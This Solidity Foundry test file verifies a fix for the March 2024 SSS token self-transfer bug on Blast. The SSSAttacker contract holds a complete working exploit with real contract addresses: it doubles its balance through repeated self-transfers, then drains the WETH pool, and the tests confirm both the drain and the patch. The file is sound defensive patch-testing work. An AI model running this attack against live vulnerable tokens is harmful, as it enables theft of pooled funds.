// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the SSS self-transfer exploit (Blast, Mar 2024).
//
// The fix (patch/fix.diff): SSS._update() credits the receiver with
//   _balances[to] += amountAfterTax;
// instead of writing back the `toBalance` snapshot it read before the sender was debited.
// For a transfer to oneself the credit then lands on the already-debited balance, so
// transfer(self, x) leaves the balance unchanged instead of doubling it.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-SSS_exp --match-path test/SSS_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IWETHMin is IERC20Min {
    function deposit() external payable;
}

interface ISSSMin is IERC20Min {
    function maxAmountPerTx() external view returns (uint256);
    function burn(uint256) external;
    function sellTaxPercent() external view returns (uint256);
}

interface IRouterMin {
    function getAmountsIn(uint256 amountOut, address[] memory path) external view returns (uint256[] memory);
    function getAmountsOut(uint256 amountIn, address[] memory path) external view returns (uint256[] memory);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPairMin {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

address constant POOL = 0x92F32553cC465583d432846955198F0DDcBcafA1;
IWETHMin constant WETH = IWETHMin(0x4300000000000000000000000000000000000004);
ISSSMin constant SSS = ISSSMin(0xdfDCdbC789b56F99B0d0692d14DBC61906D9Deed);
IRouterMin constant ROUTER_V2 = IRouterMin(0x98994a9A7a2570367554589189dC9772241650f6);

function buyPath() pure returns (address[] memory path) {
    path = new address[](2);
    path[0] = address(WETH);
    path[1] = address(SSS);
}

function sellPath() pure returns (address[] memory path) {
    path = new address[](2);
    path[0] = address(SSS);
    path[1] = address(WETH);
}

/// The DeFiHackLabs attack from test/SSS_exp.sol (testExploit body, same constants and calls),
/// moved into its own contract so it can run against both versions.
contract SSSAttacker {
    uint256 constant ETH_FLASH_AMT = 1 ether;

    function run() external {
        WETH.approve(address(ROUTER_V2), type(uint256).max);
        SSS.approve(address(ROUTER_V2), type(uint256).max);
        WETH.deposit{value: ETH_FLASH_AMT}();

        // Buy 1 ETH of SSS
        ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            ETH_FLASH_AMT, 0, buyPath(), address(this), block.timestamp
        );

        // Transfer to self until the balance reaches the target
        uint256 targetBal = ROUTER_V2.getAmountsIn(WETH.balanceOf(POOL) - 29.5 ether, sellPath())[0];
        while (SSS.balanceOf(address(this)) < targetBal) {
            SSS.transfer(address(this), SSS.balanceOf(address(this)));
        }

        // Burn the excess above the target (pair uint112 ceiling)
        SSS.burn(SSS.balanceOf(address(this)) - targetBal);

        // Push the tokens into the pair in per-tx-limit chunks
        uint256 tokensLeft = targetBal;
        uint256 maxAmountPerTx = SSS.maxAmountPerTx();
        uint256 sBalBeforeOnPair = SSS.balanceOf(POOL);
        while (tokensLeft > 0) {
            uint256 toSell = tokensLeft > maxAmountPerTx ? maxAmountPerTx - 1 : tokensLeft;
            SSS.transfer(POOL, toSell);
            tokensLeft -= toSell;
        }

        // Swap directly on the pair
        uint256 targetETH = ROUTER_V2.getAmountsOut(SSS.balanceOf(POOL) - sBalBeforeOnPair, sellPath())[1];
        IPairMin(POOL).swap(targetETH, 0, address(this), new bytes(0));

        // Emulate paying back the flash loan
        WETH.transfer(address(1), ETH_FLASH_AMT);
    }

    receive() external payable {}
}

contract SSSPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdfdcdbc789b56f99b0d0692d14dbc61906d9deed.hex";
    // The Playground runs the attack with an 8M gas limit (no gasLimits in the PoC config).
    uint256 constant ATTACK_GAS = 8_000_000;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8555", 1_110_245);
        vm.label(address(SSS), "SSS");
        vm.label(POOL, "SSS_WETH_Pair");
        vm.label(address(WETH), "WETH");
        vm.label(address(ROUTER_V2), "ThrusterRouter");
    }

    function _applyPatch() internal {
        vm.etch(address(SSS), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (SSSAttacker attacker, bool ok) {
        attacker = new SSSAttacker();
        vm.deal(address(attacker), 1 ether);
        (ok,) = address(attacker).call{gas: ATTACK_GAS}(abi.encodeCall(SSSAttacker.run, ()));
    }

    function _buy(address who, uint256 wethIn) internal returns (uint256 got) {
        vm.deal(who, wethIn);
        vm.startPrank(who);
        WETH.deposit{value: wethIn}();
        WETH.approve(address(ROUTER_V2), type(uint256).max);
        uint256 before = SSS.balanceOf(who);
        ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(wethIn, 0, buyPath(), who, block.timestamp);
        vm.stopPrank();
        got = SSS.balanceOf(who) - before;
    }

    /// Control: the unpatched token lets the attack drain the pair (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolWethBefore = WETH.balanceOf(POOL);
        (SSSAttacker attacker, bool ok) = _attack();
        assertTrue(ok, "vulnerable attack should succeed");
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH before", poolWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH after", WETH.balanceOf(POOL), 18);
        assertEq(profit, 1393.20696066122859944 ether, "same profit as the original PoC");
    }

    /// The patched token: self-transfers no longer grow the balance, the doubling loop never
    /// reaches its target and the attack runs out of gas; the pair keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWethBefore = WETH.balanceOf(POOL);
        uint256 poolSssBefore = SSS.balanceOf(POOL);
        uint256 supplyBefore = SSS.totalSupply();
        (SSSAttacker attacker, bool ok) = _attack();
        assertFalse(ok, "patched attack must revert");
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pool WETH after", WETH.balanceOf(POOL), 18);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(SSS.balanceOf(address(attacker)), 0, "attacker keeps no SSS");
        assertEq(WETH.balanceOf(POOL), poolWethBefore, "pool WETH unchanged");
        assertEq(SSS.balanceOf(POOL), poolSssBefore, "pool SSS unchanged");
        assertEq(SSS.totalSupply(), supplyBefore, "supply unchanged");
    }

    /// The attack's key step in isolation: on the patched token a self-transfer is a no-op.
    function test_patched_selfTransferIsNoOp() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 seed = _buy(alice, 1 ether);
        assertGt(seed, 0);
        emit log_named_uint("patched: alice SSS after 1 WETH buy", seed);
        vm.startPrank(alice);
        for (uint256 i = 0; i < 17; i++) {
            SSS.transfer(alice, SSS.balanceOf(alice));
        }
        vm.stopPrank();
        assertEq(SSS.balanceOf(alice), seed, "17 self-transfers leave the balance unchanged");
    }

    /// Normal use still works: a holder-to-holder transfer moves exactly the amount, and a sell
    /// to the pair pays the 2% sell tax to the token contract and returns WETH.
    function test_patched_transfersAndSellTaxStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 seed = _buy(alice, 1 ether);

        uint256 half = seed / 2;
        vm.prank(alice);
        SSS.transfer(bob, half);
        assertEq(SSS.balanceOf(alice), seed - half, "alice debited");
        assertEq(SSS.balanceOf(bob), half, "bob credited the full amount (no tax off-pool)");

        uint256 taxBefore = SSS.balanceOf(address(SSS));
        uint256 poolSssBefore = SSS.balanceOf(POOL);
        uint256 tax = half * SSS.sellTaxPercent() / 100_00;
        vm.startPrank(bob);
        SSS.approve(address(ROUTER_V2), type(uint256).max);
        ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(half, 0, sellPath(), bob, block.timestamp);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: bob WETH from selling", WETH.balanceOf(bob), 18);
        assertEq(SSS.balanceOf(bob), 0, "bob sold everything");
        assertEq(SSS.balanceOf(address(SSS)) - taxBefore, tax, "2% sell tax to the token contract");
        assertEq(SSS.balanceOf(POOL) - poolSssBefore, half - tax, "pair receives the amount after tax");
        assertGt(WETH.balanceOf(bob), 0.45 ether, "bob gets ~half the WETH back, minus 2x0.3% swap fees and 2x2% tax");
    }
}
